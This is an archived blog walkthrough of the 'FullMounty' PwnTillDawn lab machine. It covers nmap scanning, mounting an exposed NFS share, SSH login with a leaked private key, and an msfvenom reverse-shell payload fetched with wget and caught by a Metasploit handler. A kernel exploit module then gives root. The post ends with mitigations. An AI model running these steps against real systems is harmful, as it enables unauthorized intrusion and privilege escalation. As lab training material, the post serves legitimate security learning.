# FullMounty (Easy) PwnTillDawn Walkthrough.

- **Source URL:** https://medium.com/@3L4CKCYBR/badger-easy-pwntilldawn-walkthrough-50670472cc33?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260213135813/https://medium.com/@3L4CKCYBR/badger-easy-pwntilldawn-walkthrough-50670472cc33
- **Fetched:** 2026-12-13
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9655 (id 9655)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# FullMounty **(Easy) PwnTillDawn Walkthrough.**

This is Linux machine from **PwnTillDawn Platform**. It very good for enhancing hands-on skills in finding vulnerability and exploit them, Thanks to [***wizlynx group***](https://www.wizlynxgroup.com/) for this amazing machine to learn. For more Visit *PwnTillDawn* .

## Reconnaissance

To gather machine informations, you can use tools of our own or already made, I used ***nmap*** scanning tool to find more informations about the machine include *service running*, *open ports*, *versions* and other more.

`nmap -Pn -sS -sV -sC -T4 -oN nmap_results.txt 10.150.150.134`
We can see we have got some useful information, that will give a clue where we’re going. Looking on found NFS service lets look explore.

If you can mount it, you might find sensitive data or configuration files.

`showmount -e 10.150.150.134`
We found the path to */srv/exportnfs.* We can take this to our machine to see whats inside.

`mount -t nfs -o vers=3 10.150.150.134:/srv/exportsnfs /tmp/shares`
After that we can see that we got some usefully information include the ***FLAG49*** , ***id\_rsa***, *id\_rsa.pub.*

Again we got a private and public key. Through looking on the public key we found the user ***deadbeef***. Remember at beginning we found that machine runs ***ssh***, we use this private key to login to machine.

Before login we must give the private key ***id\_rsa*** proper permissions.

`chmod 600 id_rsa`
Login to the machine using *ssh* use the command. Adding **HostKeyAlgorithm=+ssh-rsa** , **PublicAcceptedAlgorithms=+ssh-rsa .**

`ssh -i id_rsa deadbeef@10.150.150.134 -o HostKeyAlgorithm=+ssh-rsa -o PublicAcceptedAlgorithms=+ssh-rsa`
**Boom..!!** We’re in . Ok listing what file user ***deadbeef*** have in home directory we found two flags. Open the FLAG50 .

Ok! trying to open FLAG51 failed because we re not the owner of the file 

Here the privilege escalations come to play we need to manipulate the system to gain root access.

## **Priviledge Escalation**

Firstly i run the *id* to see how the *deadbeef* properties belonging groups.

`id`
For this part i search for ***kernel version*** running and found some exploit online but i didn’t manage to use due i didn’t have all the dependencies like ***gcc*** in machine to compile ***c*** exploit file.

Though this also works you can take your time to try for if you will be capable to install ***gcc*** in the target machine or compile outside on ***gcc*** running on the same kernel version and deliver executable file to the machine and execute it to obtain root access.

**Option 2** : That is to create a ***reverse\_tcp*** payload using ***msfvenom*** tool and use **metasploit** listener.

Use the command.

`msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.66.66.150 LPORT=4444 -e x86/shikata_ga_nai -f elf -o rev4444.elf`
Then deliver the payload to the vulnerable machine using **python3** server.

```
#In your machine where the payload located
python3 -m http.server 8888
```
```
#In the vulnerable machine 
wget http:/<YOUR-VPN-IP ADDRESS:8888>/<YOUR PAYLOAD>
```
Without forget to assign the payload execute permissions on the target machine.

`chmod +x rev4444.elf`
Open **metasploit**.

`msfconsole`
**Set Up the Listener** on your Kali machine, to create ***reverse\_tcp*** handler to listen to our target machine we configure as follow.

```
 use exploit/multi/handler 
 setg LHOST <your-vpn-ip-address>
 set payload linux/x86/meterpreter/reverse_tcp
 exploit -z
```
And here we get the session.

So elevate *privileges* we need to use another module for *linux privc.*

```
use exploit/linux/local/rds_rds_page_copy_user_priv_esc
set session <your-session-number>
```
`exploit -z #enable to get session but kept background`
Boom….!!! we got session and shell as well so i check to so see if it has worked.

`id`
Now were **root** , lets not waste time and open the flag.

Now we are done with this machine. Thank you for Reading

## **Vulnerabilities and Mitigations for *FullMounty* Machine.**

**1.Outdated OS and Kernel :** Running Ubuntu 10.04 with kernel 2.6.32–21, exposed to several critical exploits.

**Mitigation:** Upgrade to a supported distribution or apply security patches.

**2. Weak SSH Security:** Uses old **ssh-rsa** and **ssh-dss** algorithms.

**Mitigation:** Upgrade OpenSSH, restrict cipher suites, and enforce key-based authentication.

**3. Misconfigured NFS:** Exposed NFS share (*/srv/exportnfs*

**Mitigation:** Use NFSv4, enforce strict permissions, and apply root squashing.

**4. SUID Binaries:** Potentially dangerous SUID binaries present, allowing privilege escalation.

**Mitigation:** Remove unnecessary SUID bits and audit regularly

**5. Weak Password Policy:** Possible weak passwords, vulnerable to brute force attacks.

**Mitigation:** Enforce strong password policies and use multi-factor authentication.

**6. Public Key Exposure:** SSH private keys found in exposed NFS share.

**Mitigation:** Use encrypted keys and restrict access.

Thank You ….!!! Praise the Lord Jesus Christ. Amen
